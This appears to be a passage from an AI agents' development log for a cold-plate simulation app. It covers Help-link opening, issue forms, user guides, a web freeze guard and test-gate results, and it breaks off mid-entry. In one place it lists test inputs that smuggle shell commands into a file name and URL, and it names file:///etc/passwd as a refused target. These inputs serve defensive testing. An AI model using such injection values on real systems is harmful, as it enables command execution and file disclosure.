Names: `HelpLink{label, localFile, url}`, `helpLinks()` (`std::array<HelpLink, 4>`), `kRepoUrl`, `resolveHelpTarget(link, exeDir, exists)`, `releaseName(exeDir)`, `aboutReleaseLine(identity, name)` in `cryostudio::ui`; `planOpenExternal`, `OpenPlan`, `fileExists`, `executableDirectory`, `openExternal` (and the Linux seam `openExternalWith(program, target, exeDir, timeoutMs)`) in `cryostudio`. ShellState gains `helpFallback`, `exeDir`, `releaseLine`.

How a target is handled (decision split from act). `planOpenExternal` is pure and decides first:

- Any control character (newline, NUL, escape, DEL) refuses the target.
- An `http://` or `https://` URL (scheme case-insensitive, at least one byte after the scheme, and that byte is not `/`, `?` or `#`) must be printable ASCII with no space and none of `"` `'` `` ` `` `\` `<` `>` `^` `|` `{` `}`. `&`, `;`, `$`, `(`, `)` are legal URL bytes and pass; they are inert because no shell is involved.
- Anything else must be an absolute path strictly below the executable's directory (component-wise, so `/opt/app-evil` is not under `/opt/app`; no `..` component; symbolic links are not resolved) and `exists()` must say it is there. So `file://`, `javascript:`, `ftp:`, relative paths, a leading `-` and paths outside the exe directory are refused.
- An accepted target reaches the system as ONE argument, unmodified: Linux `fork` + `execvp("xdg-open", {"xdg-open", target})` with stdio on `/dev/null`; Windows one wide string as `lpFile` of `ShellExecuteW` with no parameters (COM initialised per call and released only if this call initialised it, as `runDialog` does). A file name with spaces, quotes or shell characters is therefore plain bytes of that one argument; nothing parses it.
- Linux success: xdg-open exits 0, or is still running after 1.5 s (a detached thread reaps it). A missing xdg-open (exit 127) or a non-zero exit returns false and the shell shows the Open link window.

Commands and the output relied on:

- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::help_docs'`: `Passed`. The test runs the Linux act with a script standing in for xdg-open that records `$#` and `$1`. For a file named `` we ird';touch pwn;'$(touch pwn2)`touch pwn3`"&|.md `` it records `1` and the path byte for byte, and no `pwn*` file appears. For the URL `https://example.com/a?b=1&c=2;d=$(id)&e=$HOME` it records `1` and the same string unexpanded. Refused targets (`file:///etc/passwd`, a path outside the exe directory, a missing file, a URL with a space) return false and the recording script is never started. A script exiting 3 and a missing program return false; a script sleeping past the wait returns true. 35 refused-target spellings are asserted in the pure decision.
- The first run of that test failed two of its own cases: the test URL held a space and a brace, both refused by the rule above. The test was wrong, not the rule; the URL was changed.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane7 native`: `native build OK`, `100% tests passed, 0 tests failed out of 264`, `native ctest gate PASSED`. `cryostudio::e16_defaults` and `cryostudio::plate_import` (ruling 39) passed in it; `gpu::window_lifecycle` passed (`ctest -R window_lifecycle`, 3.1 s).
- `wincross.sh`: the first run failed `-Werror=unused-function` on a POSIX-only helper in the new test (`readFile`); fixed by guarding it with `#ifndef _WIN32`, then `wincross compile check PASSED` and the native gate was run again on that tree (the numbers above are from the second run).
- The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Recorded, accepted (differences from the spec text, none changing the design):

- The spec says POSIX `openExternal` returns false; D-E17-12 overrides it with xdg-open without a shell, built here and tested here.
- Test 1 says each `localFile` exists under `docs/user` and each `template=` file under `.github/ISSUE_TEMPLATE`. Neither directory exists before 1D.3 and 1D.1, so those two checks run only when the directory exists and print a note otherwise. 1D.3 should make the `docs/user` check unconditional. 1D.1 should likewise make the `.github/ISSUE_TEMPLATE` check unconditional. The test itself fails if `argv[1]` does not name the repository root.
- The pure decision `planOpenExternal`, `fileExists` and the Linux seam `openExternalWith` are declared in `win32_dialog.hpp`, beyond the two names the spec gives, so the decision can be tested without opening anything. `help_docs` therefore also compiles `win32_dialog.cpp`.
- Review fixes: the opener's `/dev/null` descriptor is opened `O_CLOEXEC`, and the forked child closes every descriptor from 3 up (`close_range`, a loop to the open-file limit as fallback, capped at 4096 descriptors where the limit is unknown or 1048576 or more) before `execvp`; `help_docs` opens a non-close-on-exec descriptor, has the recording script list `/proc/$$/fd`, and fails if it is there (confirmed to fail with the close removed). `planOpenExternal` also refuses a first byte after `//` of `/`, `?` or `#`, with six spellings added to the refused cases. `help_docs` fails when `argv[1]` has no `docs/` and `native/`.
- The GitHub fallback targets `blob/main` (1D open question 2): decided provisionally by E17 [F] ruling 40 (blob/main, as built; the owner may amend); a release tag would change only the URL strings in `help_links.cpp`.
- `aboutReleaseLine` takes `std::optional<std::string>` for the name, and treats an empty name as none.
- Ruling 39 (a): the new failure is a block before `if (input->channels)` for the default Waterblock run, so each of the three absences (template channels, result channels, result adaptive) fails. Ruling 39 (b): the six quads of `putBox` are now `{0,2,3,1}`, `{4,5,7,6}`, `{0,1,5,4}`, `{2,6,7,3}`, `{0,4,6,2}`, `{1,3,7,5}`; their normals, computed by hand, are -z, +z, -y, +y, -x, +x. No assertion changed; `cryostudio::plate_import` passes.

Not executed here: the `_WIN32` branches of `openExternal`, `executableDirectory` and `fileExists` (compile-checked by wincross only); the Help menu clicks and the Open link and About windows in a live window (no display driven; only `gpu::window_lifecycle` ran, which never opens Help); that a real xdg-open opens the browser on a desktop; the Windows behaviour of a local `.md` with no association falling back to the URL.

### Wave 14 merge on Linux aarch64 (2026-11-24)

1C.6 (PR #135) merged into `agent/e17-e18-integration`, with 2E.2b, 2E.3, 2A.4, 2F.2 and 2D.7 of E18 ([F] ruling 41). On the combined tree:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 265` (log `native-ctest-20261124-115052.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- `gates.sh web`: 135 test files and 2070 tests passed; all 48 goldens match (log `gates-web-20261124-115257.log`). It was run because 2D.7 changed two files under `src/`.

The merge commit of 1C.6 (`1bf225e`) resolves three conflicts and joins 1C.6 with 2E.2b: after the plain resolution `cryostudio::export_tables` failed three checks of `imageModelChecks`, which pinned the revision rule; with the join it passes.

1D.2 (PR #139) merged after that ([F] ruling 42). On the tree with it:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 266` (log `native-ctest-20261124-121215.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- The web gate was not run again: 1D.2 changes nothing under `src/`, `validation/`, `scripts/` or the package files, and none of the native files that web tests read (the list is in ruling 43; `git diff --stat` over those paths is empty for this merge).

### Web freeze: what couples `src/` and `native/` (inventory, 2026-11-24)

Read on the integration tip `1c6f11a` by two Opus agents that changed no file and ran no test; the
ctest names come from the CMake files and not from a run. It is the basis of steps W1 and W2 ([F]
ruling 45).

**Native tests that read files under `src/`.** Four, each through a CMake `ENVIRONMENT` path:

| ctest | File | What it compares | In W2 |
| --- | --- | --- | --- |
| `app::plate_material` | `src/domain/plate/plateMaterials.parity.json` | the compiled presets against the manifest, field for field | reads a native-owned copy |
| `plate::contact_materials` | `src/engine/plate/contactMaterials.parity.json` | the compiled table against the manifest, with provenance and slab pins | reads a native-owned copy |
| `cryostudio::slice_streamlines_parity` | `src/ui/platelab/sliceStreamlines.parity.json` | slice and streamline numbers against web output, by exact equality | reads a native-owned copy |
| `cryostudio::bath_string_parity` | `src/ui/platelab/bathStringParity.json` | 171 UI strings present in nine native sources | deleted |

Each of the four forces an edit under `src/` when native changes the mirrored data, because a web
test compares the same file with the web's own table.

**Native tests that read `validation/`.** About thirty read cases, web expected files, designs or
meshes, and they stay: a frozen golden is a stable reference. `cryostudio::cycle_demo1` and
`cryostudio::workshop_route_cycle` also compare a native compile with a web-authored case spec
(`--check-spec`, `--check-route-spec`), which `CLAUDE.md` already retires as policy. They are left
in place: they read `validation/` and fail only if a case input is edited.

**Web tests that read native files.**

| Web test | What it reads | In W2 |
| --- | --- | --- |
| three cases in `src/ui/platelab/platePanelModel.test.ts` | `native/apps/cryostudio/ui/platelab/controls_panel.cpp` and `plate_panel_model.cpp` | native halves deleted |
| one case in `src/engine/coupled/pool.test.ts` | `native/libs/coupled/src/coupled.cpp` | deleted |
| `src/engine/plate/transient/version.test.ts` | `validation/golden/expected/native-transient/*.json` | deleted |
| `src/store/nativeWorkshopFixture.test.ts` | `validation/designs/native-workshop-edited.design.json` | stays: a static design that no native gate rewrites |

`checkLicenses.test.ts` and `thirdPartyNotices.test.ts` write a synthetic manifest in a temporary
folder and read no real native file. E17 ruling 43 listed more native files than these; ruling 45
corrects the list.

**The license check.** `scripts/check-licenses.mjs` is the only check of the real
`native/third_party/MANIFEST.json`. It runs in the dispatch-only CI job and not in `gates:web`, so
no local gate runs it today. The freeze does not change that. It needs a native home before `src/`
or the node tooling is ever removed.

**The native gate needs nothing from node, npm or vite.** No CMake file looks for them. ctest does
need the repository around `native/`: `validation/`, the four `src/` files above, and the repo
root for `cryostudio::help_docs`.

**What the web does with native-written content** (the basis of W1's guard), each confirmed in the
web store code:

- Dropped by a web save: a capillary tube's `lengthHX`; `plate.channels.fluid`, after which the
  plate is solved as water; `plate.geometry` and `plate.generator`, after which the plate is solved
  on the session's mesh.
- Kept by a save and not solved: `plate.sourceBodies`, `plate.interfaces`, `plate.loop`,
  `plate.transient`, and `powerProfile` on a load source.
- Not visible in the file: since E18 2D the two engines use different single-phase heat transfer
  and pressure drop models, so one design gives two answers. No guard can see that; the banner has
  to say it.
- The web has no single list of the keys it knows. Its parser and sanitizers are spread over
  `src/store/designFile.ts` and the slices, which is why W1 finds dropped content by comparing a
  loaded file with its own serialization.
- The 48 goldens run the engine directly through `caseRunner`, so a guard in the store and the UI
  leaves every expected file byte-identical.

Not examined: the version constants `cycle-2.2.0` (native) and `cycle-2.2.1` (web) differ, and
what follows from that was not looked at.

### 1A.6a — The "document state" rule block (2026-11-24, branch `agent/e17/1a.6a-rule-block`, IN REVIEW)

Docs only: `CLAUDE.md`, `AGENTS.md` and this table changed. Code commit `75202b1`; the evidence commit after it changes only this file.

- Names checked at HEAD under `native/libs/app` and `native/apps/cryostudio`: `grep -rn "\b<name>\b"` for `documentKey`, `documentDirty`, `markDocumentSaved`, `markDocumentUnsaved`, `copyPlateAuthoring` (anonymous namespace in `app_state.cpp`, not in a header), `plateSectionToOjson`, `plateDocumentKey`, `graphKey`, `workshopSectionToOjson`, `serializeDesign`, `newDesign`. All exist under the names the spec uses. `documentKey` has four sections: graph, ambient, workshop, plate (`app_state.cpp` `AppState::documentKey`). `plateDocumentKey` calls `plateSectionToOjson`. The mutation-family test is in `native/libs/app/tests/document_revision_test.cpp` (header comment item 2). `.cryoruns` is defined in `native/libs/app/include/cryo/app/run_record.hpp`.
- Goldens mechanism: `scripts/generate-goldens.mjs` lines 300 and 403-420 read `nodeMajor` and `platform` back from the committed file in `--check` mode; lines 429-452 apply the case's tolerance gate when the environment differs and compare bytes otherwise. `for f in validation/golden/expected/wasm-cpu/*.json; do grep -o '"nodeMajor":[0-9]*,"platform":"[a-z0-9]*"' $f; done | sort | uniq -c` printed `48 "nodeMajor":22,"platform":"linux"`.
- Mirror: `diff <(tail -n +2 CLAUDE.md) <(tail -n +2 AGENTS.md)` printed nothing.
- `git diff 75202b1~1 75202b1 --stat`: `AGENTS.md` and `CLAUDE.md` only, the same hunks in both.
- Gates: native, wincross and web not run: docs only.

### 1B.6 — Docs of spec 1B (2026-11-24, branch `agent/e17/1b.6-docs-undo`, IN REVIEW)

Docs only: `native/apps/cryostudio/README.md`, `docs/PLAN-v2.md`, `CLAUDE.md`, `AGENTS.md` and this file changed. Code commit `31be35f`; the evidence commit after it changes only this file. No code, no test, no header.

- Read from the code at HEAD, not the spec: menu strings and shortcuts in `window_app.cpp` (`"Undo " + undoLabel()` and `"Redo " + redoLabel()` with ids `###editUndo` and `###editRedo`; `Ctrl+Z`, `Ctrl+Y` and `Ctrl+Shift+Z`; the guard is idle session, no text input, no active item, no left button; the Edit items are also disabled while `st.session.busy()`, a queued file action or open prompt); the notice text and its 4 s deadline; the labels, by `grep -n markUserEdit` over `native/` plus the `commitLoop` label arguments in `loop_panel_model.cpp` (review fix: the first grep missed eight Plate Lab loop names); the bounds in `edit_history.hpp` (`kMaxEntries = 64`, `kMaxGeometryBytes = 128 MiB`, `kMaxOtherBytes = 16 MiB`) and `trim()`'s "always keeping one undo state"; `resetForDocumentReplace` ending in `history_->clear()`; `openWindowDemo` calling `newDesign`; the Recover case of `window_app.cpp` returning "design recovery is not available yet".
- The run history sidecar is outside the history: `ui/run_history_panel_model.hpp` banner. Execution settings (CPU threads) are not in the design file: README "Run" section.
- `diff <(tail -n +2 CLAUDE.md) <(tail -n +2 AGENTS.md)` printed nothing (and `IDENTICAL` after the edit). `git diff --stat` for the code commit: `AGENTS.md` 11, `CLAUDE.md` 11, `native/apps/cryostudio/README.md` 92 insertions; `docs/PLAN-v2.md` append only (nothing above the new heading changed).
- Gates: native, wincross and web not run: docs only.
- Test 11 (manual undo walk-through): NOT RUN. Its script is spec 1B's test 11; it is for `cryostudio.exe` and the owner. The README says so and claims no step of it was seen.
- Found for the E17-F1 review, not changed here (outside this step's files): (1) `builder_view_model.hpp` gained `builderEditRestored` in 1B.5 and ruling 38 says it is in E17-F1, but the E17-F1 table has no row naming it and the header has no [F] banner; (2) the `app_state.hpp` comment at the "document edit history" block still says "1B.3 adds the workshop slice" (ruling 37's carried item); (3) the STORE RULE banner in `loadmap.hpp` still says the plate-to-cold-plate mirror goes through `updateNodeData` (ruling 38's carried item). No declaration was added to an [F] header by this step.

### 1D.1 — Issue forms (branch `agent/e17/1d.1-issue-forms`, code commit 4e80da6)

- Files: `.github/ISSUE_TEMPLATE/usability-report.yml` (5 `required: true`), `went-back-to-solidworks-ansys.yml` (6), `config.yml`, text taken verbatim from spec 1D. Test 4 is `issueFormCases` in `native/apps/cryostudio/tests/help_docs_test.cpp`, called from `main`; test 1's `.github/ISSUE_TEMPLATE` check is now unconditional (the `docs/user` check is untouched for 1D.3).
- `ctest --test-dir native/build/dev-linux-gcc -R cryostudio::help_docs`: `100% tests passed, 0 tests failed out of 1`.
- The test can fail (each break made in the worktree, run, restored; `git status` clean of them):
  - `required: true` of the usability form's `version` changed to false: `FAIL: 1D test 4: usability-report.yml field 'version' is required: true`
  - `id: expected` renamed to `id: steps`: `usability-report.yml: missing or duplicate id 'steps' (type textarea)` and `FAIL: 1D test 4: usability-report.yml every input has a unique id`
  - config.yml contact URL moved to example.com: `FAIL: 1D test 4: every contact link URL in config.yml starts with kRepoUrl`
  - `.github/ISSUE_TEMPLATE` moved away: `FAIL: 1D test 1: .github/ISSUE_TEMPLATE exists`, plus `its template exists` for both forms and `FAIL: 1D test 4: .github/ISSUE_TEMPLATE exists`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane7 native` on the committed code: `100% tests passed, 0 tests failed out of 273` / `native ctest gate PASSED`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane7`: `wincross compile check PASSED`.
- Web gate not run: nothing under `src/`, `validation/`, `scripts/` or the package files changes.
- Not verified here: both forms on the GitHub New issue page (needs the files on the default branch). Open for the owner, not settled by this step: D-E17-9 (repository visibility, engineers' accounts, triage owner) and D-E17-10 (name of the internal share for geometry; the forms only forbid attaching customer-confidential geometry). The labels usability, went-back and feedback exist on GitHub per the task.

### 1D.3 — Guides and README (Linux aarch64, 2026-11-24, branch `agent/e17/1d.3-guides-readme`, code commit 4ffad99)

Built on `agent/e17/1d.1-issue-forms`. This entry is the docs-only evidence commit on top of the code commit.

- Files: `docs/user/getting-started.md`, `docs/user/solidworks-export.md`, `README.md` (new "## User guides" before "## Architecture"), `native/apps/cryostudio/README.md` (pointer under "Run — interactive window"), `native/apps/cryostudio/tests/help_docs_test.cpp`. `ui/help_links.cpp` needs no change: its two guide entries already carry `getting-started.md` and `solidworks-export.md` and the blob/main URLs, and test 1 now checks both files exist. Nothing under `src/`; the autosave and recovery features are not mentioned (1A.4 is unmerged).
- Test 2 (`guideLabelCases`): each bold span of `docs/user/*.md` (code spans and fences blanked first) must equal one whole decoded string literal of `native/apps/cryostudio/**/*.{cpp,hpp}` and `native/libs/*/src/**/*.cpp`. The scanner skips comments, character literals and digit separators, reads raw strings, decodes `\xHH` (two digits), `\u`, `\U`, octal and simple escapes. Test directories (`tests/`) are not searched, so a label that only a test still spells does not pass. Review fix (commit after `df1d6dd`): the lines of a paragraph are joined before bold spans are read, so a span may wrap onto the next line; a list item, heading, table row or blank line ends the paragraph; `__span__` is read like `**span**`. `guideToolCases` runs the scanner, bold-span, word-count, link and README-section helpers on small inputs, so a broken helper cannot pass by finding nothing.
- Test 3 (`guideLengthAndLinkCases`): word counts (code span = one token, markdown marks and link targets removed, a word has an ASCII letter or digit) 866 for getting-started, 431 for solidworks-export (limits 900 and 450); every relative link (inline `](target)` and `[ref]: target` definitions, outside code) in both guides and in the README's User guides section resolves to a regular file, not a directory; `README.md` contains `docs/user/getting-started.md`, and the section links both guides.
- Test 1: the `docs/user` directory and the guide `localFile` checks are unconditional; the "does not exist yet" note is gone.
- Waterblock values the guides state, and where each comes from:
  - 29.2 °C mixed exit T, 200 W duty (within 0.4 W), 200 W total power, 20 g/s, 2 bar, 300 K = 26.85 °C shown as 26.9, minimum cell 0.5 mm, 12 x 10 mm die load: `cryostudio::e16_defaults` pins and the preset in `libs/app/src/app_state.cpp` (`exitRiseK=2.3923367888969`, `mixedExitT=302.392336788897` K = 29.24 °C, `duty=199.99999999869`). Spec 1D's "302.04 K = 29.19 °C" is the slip 1D.4 reported; the guide says about 29.2 °C.
  - 40 g/s, about 28.0 °C: not pinned. Measured with a temporary edit of `e16_defaults_test.cpp` (the Waterblock `mdotManual` read from an environment variable, extra fields printed), built as `cryostudio_e16_defaults_test`, run directly and reverted (`git checkout`): `mdot=0.04` gave `exitRiseK=1.19612210606584`, `mixedExitT=301.196122106066` K = 28.046 °C, `duty=199.999999998892`, `Tmax=345.567` K against 364.124 K at 20 g/s, `totalDP=3778.94` Pa against 983.988 Pa. The draft's "about 28.1 °C" is now "about 28.0 °C" (1D.4 carry item b), and "T max falls a little" is now "T max falls" (19 K). No total pressure drop value is stated: none is pinned.
  - **Resolution check**: the same runs print `resolution=2`, `AdaptiveResolutionState::BudgetExhausted`, `reason=Temperature change exceeds requested target`, and the warning `E16_RESOLUTION_UNMET`. The guide now says **Resolution check** reads **budget exhausted** (the label text of `results_panel_model.cpp`), not "may not read target met". Not pinned by a test; it is the value on this machine.
  - 1D.4 carry item (a): the arithmetic slip is in spec 1D, not the guide, so no guide text changed for it.
- Corrections against the draft, from the code:
  - Heat-load map: the right-column card is **Loads** (loads are surface loads placed on CAD geometry, with `+ Add source`); the guide says "Loads card" instead of "heat-load map" and no longer says "labelled die".
  - Triangle limit: the draft's "2,000,000 triangles" is not in the code; Adaptive preparation limits the mesh to 200,000 triangles (`GeometryPreparationLimits::maxTriangles`), so the guide says about 200,000, and 512 MiB (`kMaxGeometryFileBytes`) stays.
  - The draft's **Uniform** is the label **Uniform/manual**; plate x and y replace "heat-load map x and y".
  - New content: File menu items (`Save`, `Save As...`, `Open...`, `Open Recent`, `Export` and two export items), Edit menu (Undo), the `Save*` top-bar text as a code span, **New cold plate** with **Parallel**, **Serpentine**, **Cold plate parameters**, **Channel count**, **Cover thickness**, **Detach**, **Regenerate**, and the port tools **Place inlet** and **Place outlet** (E18 ruling 42 and 2B).
  - Cut to keep the word limits: the ask-the-maintainer sentence, the Energy balance and T base avg readouts, the "R j-c" note, the progress-bar text and part of the outline.
- Quoted labels by owning feature (a later change to one updates the guide in the same commit; `cryostudio::help_docs` fails otherwise):
  - Tabs and top bar: Builder, Workshop, Plate Lab, Results, ▶ Run, Demos, Save (top-bar button).
  - File menu (1A): File, Save, Save As..., Open..., Open Recent. Edit menu (1B): Edit (and the word Undo, plain text). Export (1C): Export, Plate summary (CSV), Temperature field for ParaView (VTK).
  - Help (1D.2): Help, About / Credits, Copy release line, Report a usability problem…, I went back to SolidWorks or ANSYS….
  - Plate Lab import: Geometry, STL units, mm (typical CAD export), inch, Import STL…, Use sample plate, Load face, -y, Bounding box, Imported CAD bodies, Load design preset, Waterblock, Geometry revision needs review before solving.; the importer messages An open edge has no paired triangle. and mesh may not be watertight; Adaptive and Uniform/manual.
  - New cold plate (E18 2A): New cold plate, Parallel, Serpentine, Cold plate parameters, Channel count, Cover thickness, Detach, Regenerate.
  - Ports (E18 2B): Port regions, Auto-propose ports, Place inlet, Place outlet.
  - Channels: Refrigerant channels, enable, Coolant phase, Single-phase (waterblock), Two-phase (boiling refrigerant), Coolant fluid, Water (R718), Inlet temperature, Mass flow ṁ, Inlet pressure, Inlet state source, From cycle.
  - Plate sim card and run: Plate sim, Material, Copper — k = 390 W/(m·K), Discretization, Minimum cell size, Run plate sim, Cancel plate job, Loads.
  - Results: T max, Total power, Plate duty, Convergence, converged, Mixed exit T, Mixed exit SH, Resolution check, budget exhausted, target met.
  - Loop and cycle: vs loop Q_evap, Apply duty + ΔP to loop, R290 chiller, 1 kW cold plate, Link to Plate Lab.
  - Quoted in plain quotes and not checked (composed at run time): "Total ΔP", "Body N".
- Commands and what they printed:
  - `ninja -C native/build/dev-linux-gcc -j 8 cryostudio_help_docs_test`, then `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::help_docs' --output-on-failure`: `100% tests passed, 0 tests failed out of 1`.
  - The tests can fail (each break made, run, restored; `git status` clean of them):
    - Test 2: `"Run plate sim"` at `controls_panel.cpp:1284` changed to `"Run plate simulation"`: `FAIL: 1D test 2: getting-started.md: bold label 'Run plate sim' is a whole string literal in the native sources`.
    - Test 3 link: `(solidworks-export.md)` changed to `(solidworks-exports.md)` in getting-started: `FAIL: 1D test 3: getting-started.md: the link 'solidworks-exports.md' resolves to a file`.
    - Test 3 words: 30 words appended to solidworks-export.md: `FAIL: 1D test 3: solidworks-export.md is under 450 words — 461 words`.
    - Test 3 README: `docs/user/getting-started.md` changed to `docs/user/started.md` in README.md: `FAIL: 1D test 3: README.md contains docs/user/getting-started.md`, plus `the README's User guides section links both guides` and `README.md: the link 'docs/user/started.md' resolves to a file`.
  - `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane7 native` on the code commit `4ffad99`: `100% tests passed, 0 tests failed out of 273` / `native ctest gate PASSED`.
  - `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane7`: `wincross compile check PASSED`.
  - Review fix, scratch copy of the repo (outside the worktree) with a wrapped `**Run plate\nsimulation**`, `__Bogus label__`, `[d](../)` and `[x][r]` with `[r]: missing-file.md` appended to getting-started.md: `FAIL: 1D test 2: ... bold label 'Run plate simulation'`, `... 'Bogus label'`, `FAIL: 1D test 3: ... the link '../' resolves to a file`, `... the link 'missing-file.md' ...`; the real tree exits 0.
  - Review fix, gates on the code commit: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane7 native`: `100% tests passed, 0 tests failed out of 273` / `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-181933.log`); `wincross.sh`: `wincross compile check PASSED`. The last commit is docs-only (this entry).
  - Web gate not run: nothing under `src/`, `validation/`, `scripts/` or the package files changes.
- Rule sentence for the "document state" block of `CLAUDE.md` and `AGENTS.md` (not edited here; the orchestrator adds it at the merge): a label quoted in docs/user is checked by cryostudio::help_docs, so a change to that label updates the guide in the same commit.
- Not verified here: no guide step was run in the GUI (test 9 is the owner's); displayed number formats (for example `0.500000` mm for **Minimum cell size**, the `Save*` top-bar text on Windows); the second example (cycle plus cold plate, section 4 of the getting-started guide) is an outline taken from the draft and its labels are checked, its steps are not run; SolidWorks option names and defaults by version; that the sample plate accepts a two-phase channel set-up with **Auto-propose ports**; `docs/` inside the release zip (step 1D.5).

### W1 — Web freeze notice and guard (Linux aarch64, 2026-11-24, branch `agent/e17/w1-web-freeze-guard`, IN REVIEW)

Built on `agent/e17-e18-integration` at `f35f776` in worktree `/home/jiachengliu/cryo-wt/lane5`. Code commit `af800fd`; review fix `8744d68` (TopBar Save swallows only the freeze refusal and rethrows any other error). No [F]-owned header changed; no file under `src/engine/`, `validation/` or `native/` changed.

Files: `src/store/freezeGuard.ts` (new: `analyzeDesignForFreeze(json)`, `hasContent`), `src/store/freezeGuardSelectors.ts` (new: `FreezeGuard`, `FreezeGuardSide`, `emptyFreezeGuard`, `clearFreezeSide`, `describeFreezePaths`, `selectSaveFreezeBlock`, `selectCycleRunFreezeBlock`, `selectPlateRunFreezeBlock`, `selectPlateIgnoredNote`), `src/ui/layout/webFreezeNotice.ts` (new: `WEB_FREEZE_NOTICE`), `appStoreTypes.ts` (`PersistenceSlice.freezeGuard`), `persistenceSlice.ts`, `cycleSlice.ts`, `plateSlice.ts`, `graphSlice.ts`, `TopBar.tsx`, `layout.css`, `ControlsPanel.tsx`, `HudPanel.tsx`, three new test files, `docs/RELEASE-NOTES.md`, `README.md`.

How "dropped" is found: the file is parsed by `parseDesignFile`, adopted by `planDesignAdoption` onto `defaultPlateLabState()` and the cycle slice's starting ambient (never the session), serialized by `serializeDesignFile`, and every key path with content in the file and absent from that result is reported (presence, not values; elements with an `id` matched by id, others by index; null, `{}` and `[]` are not content; only the shallowest missing path). A file below version 5 gets an empty list. False alarms are removed by a named list in `freezeGuard.ts`, each with its reason: React Flow node view state (`measured`, `selected`, `dragging`, `width`, `height`, `resizing`), a cold plate's `flooded: false`, `plate.floodVaporH` at 0, the channel phase pair on a two-phase design, bath keys at their defaults, and `plate.jet.fromCycle: false`; each is a key the web writes but omits at its default. Paths on `plate` go to the plate side, all others to the graph side.

"Not solved", each checked in the code: `derivePlateInput` (`plateInput.ts`) reads `discretizationRaw` only, never `sourceBodiesRaw`, `interfacesRaw`, `loopRaw` or `transientRaw`; `grep -rn powerProfile src/engine src/domain` finds nothing.

Commands and the output relied on:

- `npx tsc -b`: no output. `npm run lint`: no findings.
- `npx vitest run src/store/freezeGuard.test.ts`: `Tests  51 passed (51)`. `src/ui/layout/TopBar.test.ts`: 4 passed. `src/ui/platelab/ControlsPanel.freeze.test.ts`: 3 passed. `npx vitest run src/store src/ui`: `Test Files  57 passed (57)`, `Tests  1000 passed (1000)`; no existing test was edited.
- The table test over `validation/designs/*.json` pins: `plate-generated-serpentine` dropped `plate.generator` (plate Run and Save refused, D-E18-8); `plate-e9-transient-gpu` not-solved `plate.load.sources[0].powerProfile` (not refused); the nine "inside the set" files give empty lists, and so do their web saves and the web saves of both demos.
- Mutation check: with the named exclusion list disabled, exactly the two cases that exercise it fail (React Flow view state; keys omitted at their default).
- A one-off probe (not committed; W2 forbids web tests reading `native/`) over `native/tests/fixtures/*.json` matched the inventory: the six E15 fixtures drop `plate.channels.fluid`; the E13/E14 body fixtures list `plate.sourceBodies` and `plate.interfaces`; the loop fixtures list `plate.loop`; `plate-e14-six-faces`, `plate-2c-thin-fin` and `native-workshop-edited-precision` give empty lists.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 web` on `af800fd`: `Test Files  138 passed (138)`, `Tests  2128 passed (2128)`, `All 48 goldens match. ✓`, `web gates PASSED` (log `.gate-logs/gates-web-20261124-180534.log`).
- Native and wincross gates not run: no file under `native/` changed.

Recorded, accepted (differences from the task text, none changing the design):

- Save refuses in the store by throwing the reason from `serializeDesign()` (its `string` return type is kept, so no caller changed); the TopBar catches it, and the button is disabled anyway.
- The cycle refusal writes a failed `cycleResult` carrying the reason (the shape of the existing solve-failure result), so the status bar shows it as well.
- `clearGraph` clears the graph side too, like `setGraph`: it also replaces the whole graph.
- The workshop HUD's Run button is disabled with the same title as the top bar's; the alert text for Save and Run is a strip under the top bar, visible in every view.
- If the comparison itself throws (seen only under a test that mocks `planDesignAdoption`), the guard fails closed with one graph-side entry saying the file could not be compared.
- Not refused separately: a plate run that routes through the coupled cycle solve (a From-cycle flooded pool). It cannot be reached for such a design: the route needs a solved cycle (`cycleResult.ok`), a load clears `cycleResult`, and Run is refused while the graph side carries dropped content such as `lengthHX`.

Not verified here (no browser): how the notice wraps and reads at different widths (it is set to wrap to two lines in the 52 px bar and not to hide), its colour, the refusal strip's place and look, the tooltip text on hover, and the plate refusal and "not used" line in the Plate Lab layout. These were checked only as rendered markup.

### Wave 22 merge on Linux aarch64 (2026-11-24)

Steps 1A.6a, 1B.6, 1D.1, 1D.3 and W1 (and E18 2B.6) merged into the integration branch, then one [F] commit of corrections (the rule block's pointer-token clause and quoted-label item, the guide's hand check, two references). Gates on the merged tree with that commit:

- Native: 273 tests, all passing; log `.gate-logs/native-ctest-20261124-191731.log`. `cryostudio::coolant_preview` failed in the parallel run on "2F.5 mailbox: a newer request replaces a waiting one" and passed on the serial re-run that the gate script makes. The web gate and another lane's build were running at the same time. [F] ruling 46 records why this is a test defect.
- Windows cross-compile (`check-mingw-cross`): passed.
- Web: 138 test files and 2128 tests passed, and all 48 goldens match; log `.gate-logs/gates-web-20261124-191731.log`.

W2 is not in this merge: it stopped on its stop rule and is being finished under [F] ruling 46.

### W2 — The two trees stop reading each other (Linux aarch64, 2026-11-24, branch `agent/e17/w2-native-decoupling`, IN REVIEW)

Built on `agent/e17/w1-web-freeze-guard` at `c26d5cd` in worktree `/home/jiachengliu/cryo-wt/lane5`.
Commits `1c1da99` (native), `2e16d98` (web and the exporter list); this entry is the docs-only
evidence commit. The gates ran on `2e16d98`.

Native (tests, CMake entries and test data only):

- New `native/tests/fixtures/plateMaterials.json`, `contactMaterials.json`, `sliceStreamlines.json`:
  copies of the three `src/` files with only line 2 (`_comment`) rewritten to say the file is
  native-owned, when and from where it was copied, and (slice) that a deliberate change to the native
  slice or streamline mathematics re-baselines it. `tail -n +3` of each copy is byte-identical to
  its `src/` original; parsed without `_comment`, each equals its original. The plate manifest
  keeps the 300 K and cp(T) caveat that `app::plate_material` checks. `native/tests/fixtures/README.md`
  gains a section on the three files (no library has its own fixtures directory; the siblings live
